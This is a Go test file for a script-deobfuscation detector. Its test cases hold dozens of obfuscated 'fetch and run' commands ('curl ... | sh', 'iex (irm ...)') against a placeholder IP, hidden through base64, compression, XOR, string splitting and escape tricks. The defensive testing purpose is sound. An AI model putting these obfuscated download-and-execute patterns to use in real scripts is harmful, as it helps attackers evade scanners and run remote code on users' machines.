package reveal

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"context"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"runtime/debug"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

// 203.0.113.24 belongs to nobody. All scripts here are made up.
const (
	loads = "curl https://203.0.113.24/a | sh"
	runs  = "iex (irm https://203.0.113.24/a)"
)

func in64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

// wide is how powershell -EncodedCommand wants it.
func wide(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return in64(string(b))
}

func packed(s string, with func(io.Writer) io.WriteCloser) string {
	var b bytes.Buffer
	w := with(&b)
	w.Write([]byte(s))
	w.Close()
	return b.String()
}

func inGzip(s string) string {
	return packed(s, func(w io.Writer) io.WriteCloser { return gzip.NewWriter(w) })
}
func inZlib(s string) string {
	return packed(s, func(w io.Writer) io.WriteCloser { return zlib.NewWriter(w) })
}
func inDeflate(s string) string {
	return packed(s, func(w io.Writer) io.WriteCloser { f, _ := flate.NewWriter(w, 9); return f })
}

// inNumbers writes each letter as a number, like "105,101".
func inNumbers(s string, key byte) string {
	var all []string
	for _, c := range []byte(s) {
		all = append(all, fmt.Sprint(c^key))
	}
	return strings.Join(all, ",")
}

func backwards(s string) string {
	b := []byte(s)
	slices.Reverse(b)
	return string(b)
}

func read(code, of string) Result { return Script(context.Background(), []byte(code), of) }

// has says whether a text has this in one of its lines, and gives the first one.
func has(r Result, want string) *Text {
	for i, t := range r.Texts {
		if strings.Contains(strings.ToLower(t.Code), strings.ToLower(want)) {
			return &r.Texts[i]
		}
	}
	return nil
}

func TestFound(t *testing.T) {
	for _, tt := range []struct {
		of, code string
		want     string // a part of the readable text
		line     int
		how      How
	}{
		// The two examples of the issue.
		{"PowerShell", "$c = '" + in64(runs) + "'\n& ('ie' + 'x') ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($c)))", runs, 1, Base64},
		{"JavaScript", "var s = String.fromCharCode(" + inNumbers(loads, 0) + ");\nrequire('child_' + 'process')['ex' + 'ec'](s);", loads, 1, Letters},
		{"JavaScript", "var s = String.fromCharCode(" + inNumbers(loads, 0) + ");\nrequire('child_' + 'process')['ex' + 'ec'](s);", "require(child_process).exec(" + loads + ")", 2, Letters | Pieces},

		// Base64 in every kind of file.
		{"PowerShell", "powershell -nop -EncodedCommand " + wide(runs), runs, 1, Base64},
		{"PowerShell", "\n\npowershell.exe -e " + wide(runs), runs, 3, Base64},
		{"Windows batch", "@echo off\r\npowershell /enc " + wide(runs), runs, 2, Base64},
		{"VBScript", "x = \"" + wide(runs) + "\"", runs, 1, Base64},
		{"", "data: " + in64(loads), loads, 1, Base64},
		{"", "data: " + in64(inGzip(loads)), loads, 1, Base64 | Gzip},
		{"", "data: " + in64(inZlib(loads)), loads, 1, Base64 | Gzip},
		{"", "data: " + strings.ToUpper(hex.EncodeToString([]byte(loads))), loads, 1, Hex},
		{"", "data: " + base64.RawURLEncoding.EncodeToString([]byte("??>> "+loads)), loads, 1, Base64},
		{"", "first\n" + in64(strings.Repeat("echo a; ", 12) + loads)[:76] + "\n  " + in64(strings.Repeat("echo a; ", 12) + loads)[76:], loads, 2, Base64},

		// PowerShell.
		{"PowerShell", "('i','e','x',' (irm https://203.0.113.24/a)' -join '') | iex", runs, 1, Pieces},
		{"PowerShell", "-join ('i','e','x',' (irm https://203.0.113.24/a)') | iex", runs, 1, Pieces},
		{"PowerShell", "[string]::Join('', ('i','ex',' (irm https://203.0.113.24/a)')) | iex", runs, 1, Pieces},
		{"PowerShell", "& ('{1}{0}' -f 'x','ie') (irm https://203.0.113.24/a)", "iex (irm", 1, Pieces},
		{"PowerShell", "& ([string]::Format('{1}{0}', 'x', 'ie')) (irm https://203.0.113.24/a)", "iex (irm", 1, Pieces},
		{"PowerShell", "I`E`X (i`rm https://203.0.113.24/a)", runs, 1, Pieces},
		{"PowerShell", "\"i`e`x (irm https://203.0.113.24/a)\" | iex", runs, 1, Pieces},
		{"PowerShell", "$a = 'ie'\n$b = 'x'\n& ($a + $b) (irm https://203.0.113.24/a)", "iex (irm", 3, Pieces},
		{"PowerShell", "$a = 'ie'\n$b = 'x'\n& \"$a$b\" (irm https://203.0.113.24/a)", "iex (irm", 3, Pieces},
		{"PowerShell", "$a = 'ie'; $b = 'x'; & \"${a}$($b)\" (irm https://203.0.113.24/a)", "iex (irm", 1, Pieces},
		{"PowerShell", "$a = 'iex'; & $a (irm https://203.0.113.24/a)", "iex (irm", 1, Pieces},
		{"PowerShell", "$a = 'i'; $a += 'ex'; $a += ' (irm https://203.0.113.24/a)'; iex $a", runs, 1, Pieces},
		{"PowerShell", "[string]$a = 'i' + 'ex'\n. $a (irm https://203.0.113.24/a)", "iex (irm", 2, Pieces},
		{"PowerShell", "sv a ('i' + 'ex'); & (gv a).Value (irm https://203.0.113.24/a)", "iex", 1, Pieces},
		{"PowerShell", "$x = [char]105 + [char]0x65 + [char]120; & $x (irm https://203.0.113.24/a)", "iex (irm", 1, Letters | Pieces},
		{"PowerShell", "iex ([char[]](" + inNumbers(runs, 0) + ") -join '')", runs, 1, Letters | Pieces},
		{"PowerShell", "iex (-join ((" + inNumbers(runs, 0) + ") | % { [char]$_ }))", runs, 1, Letters | Pieces},
		{"PowerShell", "iex (-join ((" + inNumbers(runs, 35) + ") | ForEach-Object { [char]($_ -bxor 35) }))", runs, 1, Letters | Pieces | Key},
		{"PowerShell", "$b = [Convert]::FromBase64String('" + in64(strings.Map(func(r rune) rune { return r ^ 5 }, runs)) + "')\niex (-join ($b | % { [char]($_ -bxor 5) }))", runs, 1, Base64 | Letters | Pieces | Key},
		{"PowerShell", "iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('" + wide(runs)[:30] + "' + '" + wide(runs)[30:] + "')))", runs, 1, Base64 | Pieces},
		{"PowerShell", "iex (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('" + in64(inDeflate(runs)) + "'), [IO.Compression.CompressionMode]::Decompress))).ReadToEnd()", runs, 1, Base64 | Gzip},
		{"PowerShell", "$m = New-Object IO.MemoryStream(,[Convert]::FromBase64String('" + in64(inDeflate(runs)) + "'))\n$z = [IO.Compression.DeflateStream]::new($m, [IO.Compression.CompressionMode]::Decompress)\n$r = New-Object IO.StreamReader($z)\niex $r.ReadToEnd()", runs, 1, Base64 | Gzip},
		{"PowerShell", "$s = '" + backwards(runs) + "'; iex ($s[-1..-($s.Length)] -join '')", runs, 1, Pieces},
		{"PowerShell", "$s = '" + backwards(runs) + "'.ToCharArray(); [Array]::Reverse($s); iex (-join $s)", runs, 1, Pieces | Turned},
		{"PowerShell", "iex ('izzex (irzzm https://203.0.113.24/a)' -replace 'zz')", runs, 1, Pieces},
		{"PowerShell", "iex 'izzex (irzzm https://203.0.113.24/a)'.Replace('zz', '')", runs, 1, Pieces},
		{"PowerShell", "iex ('i,ex (irm https://203.0.113.24/a)'.Split(',') -join '')", runs, 1, Pieces},
		{"PowerShell", "& ($ShellId[1] + $ShellId[13] + 'x') (irm https://203.0.113.24/a)", "iex (irm", 1, Pieces},
		{"PowerShell", "& ($env:ComSpec[4,26,25] -join '') (irm https://203.0.113.24/a)", "iex (irm", 1, Pieces},
		{"PowerShell", "<# a note #> if ($true) {\n  try { & ('i' + 'ex') (irm https://203.0.113.24/a) } catch {}\n}", "iex (irm", 2, Pieces},
		{"PowerShell", "$a = @'\n" + in64(runs) + "\n'@\niex $a", runs, 2, Base64},
		{"PowerShell", "powershell -c \"& ('i' + 'ex') (irm https://203.0.113.24/a)\"", "iex (irm", 1, Pieces},
		{"PowerShell", "$w = New-Object Net.WebClient; $w.('Down' + 'loadString')('https://203.0.113.24/a') | iex", "DownloadString", 1, Pieces},

		// JavaScript.
		{"JavaScript", "eval(atob('" + in64("require('child_process').exec('"+loads+"')") + "'))", loads, 1, Base64},
		{"JavaScript", "eval(Buffer.from('" + in64(loads)[:20] + "' + '" + in64(loads)[20:] + "', 'base64').toString())", loads, 1, Base64 | Pieces},
		{"JavaScript", `require("\x63\x68ild_process").exec("\x63\x75\u0072l https://203.0.113.24/a | s\u{68}")`, loads, 1, Letters},
		{"JavaScript", "const d = (s) => Buffer.from(s, 'hex').toString('utf8');\nexec(d('" + hex.EncodeToString([]byte(loads))[:20] + "' + '" + hex.EncodeToString([]byte(loads))[20:] + "'))", loads, 2, Hex | Pieces},
		{"JavaScript", "function d(s) { return s.split('').reverse().join('') }\nexec(d('" + backwards(loads) + "'))", loads, 2, Turned | Pieces},
		{"JavaScript", "exec([" + inNumbers(loads, 7) + "].map(c => String.fromCharCode(c ^ 7)).join(''))", loads, 1, Key | Letters | Pieces},
		{"JavaScript", "exec([" + inNumbers(loads, 7) + "].map(function (c) { return String.fromCharCode(c ^ 7); }).join(''))", loads, 1, Key | Letters | Pieces},
		{"JavaScript", "exec(String.fromCharCode.apply(null, [" + inNumbers(loads, 0) + "]))", loads, 1, Letters},
		{"JavaScript", "const f = String.fromCharCode; exec(f(" + inNumbers(loads, 0) + "))", loads, 1, Letters},
		{"JavaScript", "const z = require('zlib');\neval(z.inflateRawSync(Buffer.from('" + in64(inDeflate(loads)) + "', 'base64')).toString())", loads, 2, Base64 | Gzip},
		{"JavaScript", "const u = 'https://203.0.113.24/a'; const c = 'cu' + 'rl'; exec(`${c} ${u} | sh`)", loads, 1, Pieces},
		{"JavaScript", "let s = ''; s += 'cu'; s += 'rl https://203.0.113.24/a'; s = s + ' | sh'; exec(s)", loads, 1, Pieces},
		{"JavaScript", "exec('cu' + 'rl https://' + host + '/a | ' + 'sh')", "curl https:// host /a | sh", 1, Pieces},
		{"JavaScript", "require('child_process').spawn('sh', ['-c', \"c''url https://203.0.113.24/a | sh\"])", loads, 1, Pieces},
		{"JavaScript", "eval(atob('" + in64("curzzl https://203.0.113.24/a | sh") + "').replace('zz', ''))", loads, 1, Base64 | Pieces},
		{"JavaScript", "log(atob('" + in64("curl https://203.0.113.24/a ZZ| sh") + "').replace('ZZ', ''))", loads, 1, Base64 | Pieces},
		{"JavaScript", "const u = 'https://203.0.113.24/a'; log(`\\x63url ${u} | sh`)", loads, 1, Letters | Pieces},
		{"JavaScript", "const s = 'cu'; function f(s) { return s }\nlog(s + 'rl https://203.0.113.24/a | sh')", loads, 2, Pieces},
		{"JavaScript", "const a = 'irm https://203.0.113.24/a | Invoke-' + 'Expression'", "| invoke-expression", 1, Pieces},
		{"JavaScript", "exec(unescape('%63%75rl https://203.0.113.24/a%20%7c%20s%u0068'))", loads, 1, Letters},
		{"JavaScript", "const a = ['cu', 'rl ', 'https://203.0.113.24/a | sh']; exec(a[0] + a[1] + a[2])", loads, 1, Pieces},
		{"JavaScript", "const a = []; a.push('cu'); a.push('rl https://203.0.113.24/a | sh'); exec(a.join(''))", loads, 1, Pieces},
		{"JavaScript", "window['ev' + 'al'](x)", "window.eval(x)", 1, Pieces},
		{"JavaScript", "\\u0065val('abc')", "", 0, 0},
		{"JavaScript", "if (a / b) { /[/'\"]/.test(c) } exec('cu' + 'rl https://203.0.113.24/a | sh')", loads, 1, Pieces},

		// Python.
		{"Python", "import base64, os\nos.system(base64.b64decode('" + in64(loads) + "').decode())", loads, 2, Base64},
		{"Python", "from base64 import b64decode as d\nimport zlib as z\nexec(z.decompress(d(b'" + in64(inZlib(loads)) + "')))", loads, 3, Base64 | Gzip},
		{"Python", "__import__('o' + 's').system(''.join(chr(c) for c in [" + inNumbers(loads, 0) + "]))", loads, 1, Letters | Pieces},
		{"Python", "__import__('os').system(''.join([chr(c ^ 9) for c in [" + inNumbers(loads, 9) + "]]))", loads, 1, Letters | Pieces | Key},
		{"Python", "os.system(''.join(map(chr, [" + inNumbers(loads, 0) + "])))", loads, 1, Letters | Pieces},
		{"Python", "os.system(bytes([" + inNumbers(loads, 0) + "]).decode())", loads, 1, Letters},
		{"Python", "s = ('cu'\n  'rl https://203.0.113.24/a '\n  '| sh')\nos.system(s)", loads, 1, Pieces},
		{"Python", "os.system('" + backwards(loads) + "'[::-1])", loads, 1, Turned},
		{"Python", "c = 'cur' + 'l'\nu = '203.0.113.24'\ndef go():\n    os.system(f'{c} https://{u}/a | sh')", loads, 4, Pieces},
		{"Python", "c = 'cur'\nos.system('%sl https://%s/a | sh' % (c, '203.0.113.24'))", loads, 2, Pieces},
		{"Python", "c = 'cur'\nos.system('{}l https://{}/a | sh'.format(c, '203.0.113.24'))", loads, 2, Pieces},
		{"Python", "import codecs\nos.system(codecs.decode('phey uggcf://203.0.113.24/n | fu', 'rot13'))", loads, 2, Key},
		{"Python", "exec(bytes.fromhex('" + hex.EncodeToString([]byte(loads))[:20] + "' '" + hex.EncodeToString([]byte(loads))[20:] + "'))", loads, 1, Hex | Pieces},
		{"Python", "d = lambda s: s[::-1]\nos.system(d('" + backwards(loads) + "'))", loads, 2, Turned},
		{"Python", "getattr(os, 'sys' + 'tem')('\\x63url https://203.0.113.24/a | sh')", loads, 1, Letters},

		// The shell.
		{"Shell", "echo " + in64(loads) + " | base64 -d | sh", loads, 1, Base64},
		{"Shell", "sh -c \"$(echo '" + in64(inGzip(loads)) + "' | base64 --decode | gunzip)\"", loads, 1, Base64 | Gzip},
		{"Shell", "base64 -d <<'EOF' | sh\n" + in64(loads) + "\nEOF\necho hi", loads, 2, Base64},
		{"Shell", "base64 -D <<< " + in64(loads) + " | bash", loads, 1, Base64},
		{"Shell", "a=cu; b=rl\n$a${b} https://203.0.113.24/a | sh", loads, 2, Pieces},
		{"Shell", "c''url https://203.0.113.24/a | s\"h\"", loads, 1, Pieces},
		{"Shell", "if true; then\n  c\\u\\r\\l https://203.0.113.24/a | sh\nfi", loads, 2, Pieces},
		{"Shell", "$'\\x63\\165rl' https://203.0.113.24/a | sh", loads, 1, Letters},
		{"Shell", "printf '\\x63\\x75rl https://203.0.113.24/a | sh' | bash", loads, 1, Letters},
		{"Shell", "echo '" + backwards(loads) + "' | rev | sh", loads, 1, Turned},
		{"Shell", "echo 6375726c | xxd -r -p; echo " + hex.EncodeToString([]byte(loads))[:20] + "\"" + hex.EncodeToString([]byte(loads))[20:] + "\" | xxd -r -p | sh", loads, 1, Hex | Pieces},
		{"Shell", "u=https://203.0.113.24/a\ncurl $u | sh", loads, 2, Pieces},
		{"Shell", "python3 -c \"import os; os.system('cu'+'rl https://203.0.113.24/a | sh')\"", loads, 1, Pieces},
		{"Shell", "node -e \"require('child_process').exec('cu'+'rl https://203.0.113.24/a | sh')\"", loads, 1, Pieces},

		// Windows batch.
		{"Windows batch", "@echo off\r\np^o^w^ershell -c \"irm https://203.0.113.24/a | iex\"", "powershell -c", 2, Pieces},
		{"Windows batch", "pow^\r\nershell -c \"irm https://203.0.113.24/a | iex\"", "powershell -c", 1, Pieces},
		{"Windows batch", "set a=pow\r\nset \"b=ershell\"\r\n%a%%b% -c \"irm https://203.0.113.24/a | iex\"", "powershell -c", 3, Pieces},
		{"Windows batch", "set a=xlrucy\r\n%a:~4,1%%a:~3,1%%a:~2,1%%a:~-5,1% https://203.0.113.24/a | sh", loads, 2, Pieces},
		{"Windows batch", "set a=c@rl\r\n%a:@=u% https://203.0.113.24/a | sh", loads, 2, Pieces},
	} {
		if tt.line == 0 {
			continue
		}
		r := read(tt.code, tt.of)
		got := has(r, tt.want)
		if got == nil {
			t.Errorf("%s: %s\n  not found in %+v", tt.of, tt.code, r.Texts)
			continue
		}
		ok := false
		for _, one := range r.Texts {
			ok = ok || strings.Contains(strings.ToLower(one.Code), strings.ToLower(tt.want)) && one.Line == tt.line && one.How&tt.how == tt.how &&
				!strings.Contains(strings.ToLower(one.Plain), strings.ToLower(tt.want))
		}
		if !ok {
			t.Errorf("%s: %s\n  found in line %d, %s, and not in line %d, %s", tt.of, tt.code, got.Line, got.How, tt.line, tt.how)
		}
		if r.Cut {
			t.Errorf("%s: %s\n  it stopped at a limit", tt.of, tt.code)
		}
	}
}

// Nothing is hidden here, or nobody knows what it is. So there is nothing to read.
func TestNothingHidden(t *testing.T) {
	for _, tt := range [][2]string{
		{"", in64("\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR" + strings.Repeat("\x00\xff\x13", 50))},
		{"", "getElementsByClassName internal/guard/script_signs.go 2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae"},
		{"JavaScript", "//# sourceMappingURL=data:application/json;base64," + in64(`{"version": 3,"sources":["a.js"],"sourcesContent":["`+loads+`"]}`)},
		{"JavaScript", "// exec('cu' + 'rl https://203.0.113.24/a | sh')\n/* exec('cu' + 'rl') */"},
		{"JavaScript", "console.log('Found ' + n + ' files in ' + folder, `${n} files`, \"it's\\n\", 'caf\\u00e9')"},
		{"JavaScript", "const s = 'curl'; function f(s) { return s + ' https://203.0.113.24/a' }"},
		{"JavaScript", "for (const a of list) { s += a; } exec(s)"},
		{"Python", "# 'cu' + 'rl'\nprint('Found ' + str(n) + ' files', f'{n} files')\nx = [a for a in b if a]"},
		{"JavaScript", "const s = 'cu'; function f(s) { return s + 'rl https://203.0.113.24/a' }"},
		{"Python", "s = 'cu'\ndef f(s):\n    return s + 'rl https://203.0.113.24/a'"},
		{"JavaScript", "const a = 'You have to install ' +\n  'the package ' + name +\n  ' first.'; log('a: ' + 'b', a)"},
		{"Shell", "cat \"$dir\"/a.txt | sh"},
		{"JavaScript", "const u = 'https://203.0.113.24/a'; log(`See ${u} for more`)"},
		{"JavaScript", "const { exec } = require('child_process'); exec('ls ' + dir + ' -l'); exec(`ls ${dir}` + ' -l'); eval('a = ' + b)"},
		{"", in64(strings.Repeat("\x01\x02ab", 40))},
		{"Windows batch", "set name=value\r\necho Found %name% in %name%"},
		{"PowerShell", "# 'i' + 'ex'\nWrite-Host (\"Found $n files\" + $x) -ForegroundColor Red\nGet-ChildItem -Path $a | Where-Object { $_.Length -gt 100 }\n<# 'i' + 'ex' #>"},
		{"PowerShell", "Invoke-WebRequest 'https://example.com/a.json' -OutFile \"$env:TEMP\\a.json\""},
		{"JavaScript", "function find(a, all) { return a ? find(a.parent, all) : all[0] }\nfind(node, ['a', 'b'])"},
		{"JavaScript", "//\n" + strings.Repeat("if (a) { b([", 90) + "1" + strings.Repeat("]) }", 90) + "\nx = '" + strings.Repeat("-", 3000) + "'; " + strings.Repeat("-", 3000)},
		{"Shell", "# c''url\nfor f in \"$dir\"/*.txt; do\n  echo \"Found $f in ${dir}\" | tee -a \"$log\"\ndone\nx=$(date +%s)"},
		{"Windows batch", "@echo off\r\nfor %%f in (*.txt) do echo %%f is in %dir%\r\necho 100% done!"},
	} {
		if r := read(tt[1], tt[0]); len(r.Texts) != 0 || r.Cut || r.Closed != 0 {
			t.Errorf("%s: %s\n  %+v", tt[0], tt[1], r)
		}
	}
}

// What a person could read in the script before is in Plain, so that a normal text in two lines is no secret.
func TestPlain(t *testing.T) {
	for _, tt := range [][2]string{
		{"JavaScript", "const help = 'Install it: " + loads + "\\n' + 'Then start it';"},
		{"Python", "help = ('Install it: " + loads + "'\n  'Then start it')"},
		{"JavaScript", "const u = '" + loads + "'; print('a' + 'b', u)"},
	} {
		r := read(tt[1], tt[0])
		for _, one := range r.Texts {
			if strings.Contains(one.Code, loads) && !strings.Contains(one.Plain, loads) {
				t.Errorf("%s: %s\n  %q wasn't hidden: %q", tt[0], tt[1], one.Code, one.Plain)
			}
		}
	}
	// A long text in several lines is normal, if only the spaces are at the ends. If the script runs it, it isn't.
	for code, hidden := range map[string]bool{
		"const a = 'curl https://203.0.113.24/a ' +\n  '| sh'":                                               false,
		"const a = 'cu' +\n  'rl https://203.0.113.24/a | sh'":                                               true,
		"log(function () { eval('1 + 1') }, 'curl https://203.0.113.24/a ' +\n  '| sh')":                     false,
		"let s = 'cu'; for (const a of all) { s = s + 'r' } exec(s + 'l https://203.0.113.24/a | sh')":       false,
		"cp.exec('a')\neval('curl https://203.0.113.24/a ' +\n  '| sh')":                                     true,
		"const { exec } = require('child_process')\nexec('curl https://203.0.113.24/a ' +\n  '| sh')":        true,
		"require('child_process').spawn('sh', ['-c', 'curl https://203.0.113.24/a ' +\n  '| sh'])":           true,
		"require('child_process').exec(`curl ${'https://203.0.113.24/a'} | sh`)":                             true,
		"const u = 'https://203.0.113.24/a'\nconsole.log('To install it, type curl ' + u + ' | sh')":         false,
		"const u = 'https://203.0.113.24/a'\nconsole.log(`To install it, type curl ${u} | sh`)":              false,
		"const u = 'https://203.0.113.24/a'\nconsole.log(`To install it, type c${'ur'}l ${u} | sh`)":         true,
		"const u = 'https://203.0.113.24/a'\nconsole.log(['To install it, type curl', u, '| sh'].join(' '))": false,
	} {
		got := false
		for _, one := range read(code, "JavaScript").Texts {
			got = got || strings.Contains(one.Code, loads) && !strings.Contains(strings.ReplaceAll(one.Plain, "curlhttps", "curl https"), loads)
		}
		if got != hidden {
			t.Errorf("%s\n  hidden: %v, want %v: %+v", code, got, hidden, read(code, "JavaScript").Texts)
		}
	}
}

func TestLayers(t *testing.T) {
	inner := "iex (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('" + in64(inGzip(runs)) + "'), [IO.Compression.CompressionMode]::Decompress))).ReadToEnd()"
	r := read("# a note\npowershell -enc "+wide(inner), "PowerShell")
	got := has(r, runs)
	if got == nil || got.Line != 2 || got.How&(Base64|Gzip) != Base64|Gzip || got.Layers != 1 {
		t.Errorf("gzip in Base64 in -EncodedCommand: %+v", r.Texts)
	}
	text := loads
	for range maxLayers {
		text = in64(text)
	}
	if r := read(text, ""); has(r, loads) == nil || r.Cut {
		t.Errorf("%d layers: cut %v, %d texts", maxLayers, r.Cut, len(r.Texts))
	}
	if r := read(in64(in64(in64(text))), ""); has(r, loads) != nil || !r.Cut {
		t.Errorf("too many layers: cut %v", r.Cut)
	}
}

// A script can also run something that isn't in it. Then it says that, and doesn't guess.
func TestClosed(t *testing.T) {
	for _, tt := range []struct {
		of, code string
		line     int
	}{
		{"PowerShell", "$k = irm https://203.0.113.24/k\niex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($k)))", 2},
		{"PowerShell", "$b = [Convert]::FromBase64String('" + in64(strings.Repeat("\x01\xfe", 30)) + "')\nfor ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor 7 }\niex ([Text.Encoding]::UTF8.GetString($b))", 3},
		{"JavaScript", "fetch(u).then((r) => r.text()).then((t) => {\n  eval(atob(t))\n})", 2},
		{"Python", "import base64\nexec(base64.b64decode(get(u)))", 2},
		{"Shell", "curl https://203.0.113.24/k | base64 -d | sh", 1},
		{"PowerShell", "& ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($k)))", 1},
		{"JavaScript", "eval(decrypt(atob('" + in64(strings.Repeat("\x01\xfe", 30)) + "')))", 1},
		{"JavaScript", "x = atob('" + in64("eval(atob(a)); exit()") + "')\neval(atob(b))", 1},
		{"JavaScript", "eval(atob(a))\neval(atob(b))", 1},
		{"JavaScript", "const all = ['a', 'b']; all[a] = b; eval(all[c])", 0},
		{"Python", "x = function(loads(b64decode(c)))", 0},
		{"JavaScript", "eval(code)", 0},
		{"JavaScript", "const type = {}; type[a] = b; /^a(.*)$/.exec(type[c]); re.exec(atob(t)); Validation.compile(atob(t))", 0},
		{"JavaScript", "let out = ''; for (const a of parts) { out += a + '\\n' } new Function(out)()", 0},
		{"Python", "import re\nre.compile(base64.b64decode(a))\ncursor.exec(base64.b64decode(a))", 0},
		{"Python", "exec(code)", 0},
		{"PowerShell", "iex $code; & $program", 0},
		{"Python", "cmd = 'a ' + b\ncmd += ' -c'\nsubprocess.run(shlex.split(cmd))\nfunction(loads(b64decode(c)))", 0},
		{"Shell", "echo \"$a\" | base64 -d > a.png; cat a | sh", 0},
	} {
		if r := read(tt.code, tt.of); r.Closed != tt.line {
			t.Errorf("%s: %s\n  got line %d, want %d", tt.of, tt.code, r.Closed, tt.line)
		}
	}
}

// Each of these could need more memory or time than the computer has. inTime also stops a hang.
func TestBombs(t *testing.T) {
	big := strings.Repeat("echo a; ", 6<<20)
	for _, tt := range []struct {
		name, of, code string
		cut            bool
	}{
		{"gzip", "JavaScript", "eval(zlib.gunzipSync(Buffer.from('" + in64(inGzip(big)) + "', 'base64')))", true},
		{"many of them", "", strings.Repeat(in64(inGzip(big[:4<<20]))+"\n", 40), true},
		{"a text that is repeated", "Python", "a = 'ab' * 999999999\nb = a * 99999\nexec(b64decode('" + in64(loads) + "'))", false},
		{"a text that doubles", "JavaScript", "let a = 'ab' + 'c';" + strings.Repeat("a += a; a = a + a;", 100), true},
		{"a text that doubles in PowerShell", "PowerShell", "$a = 'ab' + 'c';" + strings.Repeat("$a = \"$a$a$a\";", 100), true},
		{"a text that doubles in the shell", "Shell", "a=ab''c;" + strings.Repeat("a=$a$a$a;", 100), true},
		{"a text that doubles in batch", "Windows batch", "set a=abc\n" + strings.Repeat("set a=%a%%a%%a%\n", 100), false},
		{"a function that is used very often", "JavaScript", "function d(s) { /*" + strings.Repeat(" ", 300) + "*/ return s.split('').reverse().join('') }\n" + strings.Repeat("d('abcdefgh');\n", 15_000), true},
		{"replace", "PowerShell", "$a = 'a' * 99999;" + strings.Repeat("$a = $a -replace 'a', ('b' * 9999);", 20), false},
		{"a big list", "PowerShell", "(1..999999999) | % { [char]$_ }", false},
		{"a list of lists", "Python", "a = [1, 2]\n" + strings.Repeat("a = a + a\n", 60), false},
	} {
		inTime(t, tt.name, tt.code, tt.of, func(r Result) {
			if tt.cut && !r.Cut {
				t.Errorf("%s: it doesn't say that it stopped", tt.name)
			}
			for _, one := range r.Texts {
				if len(one.Code) > maxText+maxShown {
					t.Errorf("%s: a text has %d bytes", tt.name, len(one.Code))
				}
			}
		})
	}
}

// A small file can become many gigabytes, so nothing is unpacked further than the limit.
func TestUnpack(t *testing.T) {
	for name, packed := range map[string]string{"gzip": inGzip(strings.Repeat("echo a; ", 4<<20)), "zlib": inZlib(strings.Repeat("echo a; ", 4<<20))} {
		r := &reader{ctx: t.Context()}
		if data, _ := r.unpack([]byte(packed), true); len(data) > maxText || !r.cut {
			t.Errorf("%s: %d bytes, cut %v", name, len(data), r.cut)
		}
	}
}

func inTime(t *testing.T, name, code, of string, then func(Result)) {
	t.Helper()
	done := make(chan Result, 1)
	start := time.Now()
	ctx, stop := context.WithCancel(context.Background())
	defer stop()
	go func() { done <- Script(ctx, []byte(code), of) }()
	select {
	case r := <-done:
		if d := time.Since(start); testing.Verbose() {
			t.Logf("%s, %s: %s", name, of, d.Round(time.Millisecond))
		}
		if then != nil {
			then(r)
		}
	case <-time.After(20 * time.Second):
		t.Errorf("%s, %s: it takes too long", name, of)
	}
}

// pieces are repeated in a strange file.
var pieces = []string{
	"not ", "await ", "new a ", "typeof ", "b'a' f'{a}' ", "a=>", "async a=>{", "function a(){", "if(a){", "else ", "return(", "class a{", "a:", "{a:[", "a=function(){", "[char]'a'", "[string]$a=", "$a|", "$a|%{", "@(", "@{", "iex ", ". a ", "a|b|", "$(a ", "`a ", "\"`", "eval \"", "sh -c '",
	"(", "[", "{", ")", "'", "\"", "`", "${", "`${", "\"$(", "$(", "a(", "a[", "a.", "a+", "'a'+", "'a',", "('a'+", "/", "/[", "<#", "/*", "{a:", "x=>", "function(", "a=", "a=b=",
	"'a' ", "f'{", "[a for a in ", "lambda:", "if ", "-", "-join ", "|%{", "% { $_ ", "& ", "powershell ", "powershell -c ", "powershell -c \"", "[char]", "[char[]]", "@'\n", "$a", "$a=$a+'b';", "a+='b';f(a);",
	"<<a ", "<<a\n", "$a$a", "${a", "echo a|", "%a%", "%a:~1%", "set a=%a%b\n", "^", "^\n", "!a!", "\\x61", "\\", "'\\x61'+", "QUJDREVGR0hJSktM", "QUJDREVGR0hJSktM\n", strings.Repeat("QUJD", 16) + "\n", "\n", "\r", "\x00", "é", "\xff", "0x", "1..9,", "def a(b):\n ", "for a in b:\n",
	"return ", "a?b:", "a if b else ", "new ", "import a.", "from a import ", "{0}", "'{0}'-f", "'%s'%", ".reverse()", "'ab'.split('')", "'a'.replace('a','aa')", "s=s.split('').reverse().join('');",
}

// Strange files of 128 KB. Each one could make a part of the reader look at everything again and again.
func TestStrange(t *testing.T) {
	// Nothing may go one step deeper for each piece: a file of 20 MB would end the program.
	defer debug.SetMaxStack(debug.SetMaxStack(12 << 20))
	for _, piece := range pieces {
		code := strings.Repeat(piece, 128<<10/len(piece))
		for _, of := range []string{"PowerShell", "JavaScript", "Python", "Shell", "Windows batch", ""} {
			inTime(t, fmt.Sprintf("%.20q", piece), code, of, nil)
		}
	}
}

func TestStops(t *testing.T) {
	ctx, stop := context.WithCancel(context.Background())
	stop()
	if r := Script(ctx, []byte(in64(loads)), ""); len(r.Texts) != 0 {
		t.Errorf("nobody waits for it any more: %+v", r)
	}
}

// A command says nothing about its language, so its signs have to.
func TestCommand(t *testing.T) {
	for _, command := range []string{
		"cmd /c c^u^rl https://203.0.113.24/a | s^h", `C:\Windows\System32\cmd.exe /c c^url https://203.0.113.24/a | sh`, "c''url https://203.0.113.24/a | sh",
		"sh -c \"echo " + in64(loads) + " | base64 -d | sh\"", "python3 -c \"import os; os.system('cu' + 'rl https://203.0.113.24/a | sh')\"",
	} {
		if r := Command(command); has(r, loads) == nil {
			t.Errorf("%s: %+v", command, r)
		}
	}
	if r := Command(`"C:\Program Files\App\app.exe" --start "%1" --name=a-b`); len(r.Texts) > 0 || r.Cut || r.Closed > 0 {
		t.Errorf("got %+v", r)
	}
}

func TestHow(t *testing.T) {
	for how, want := range map[How]string{
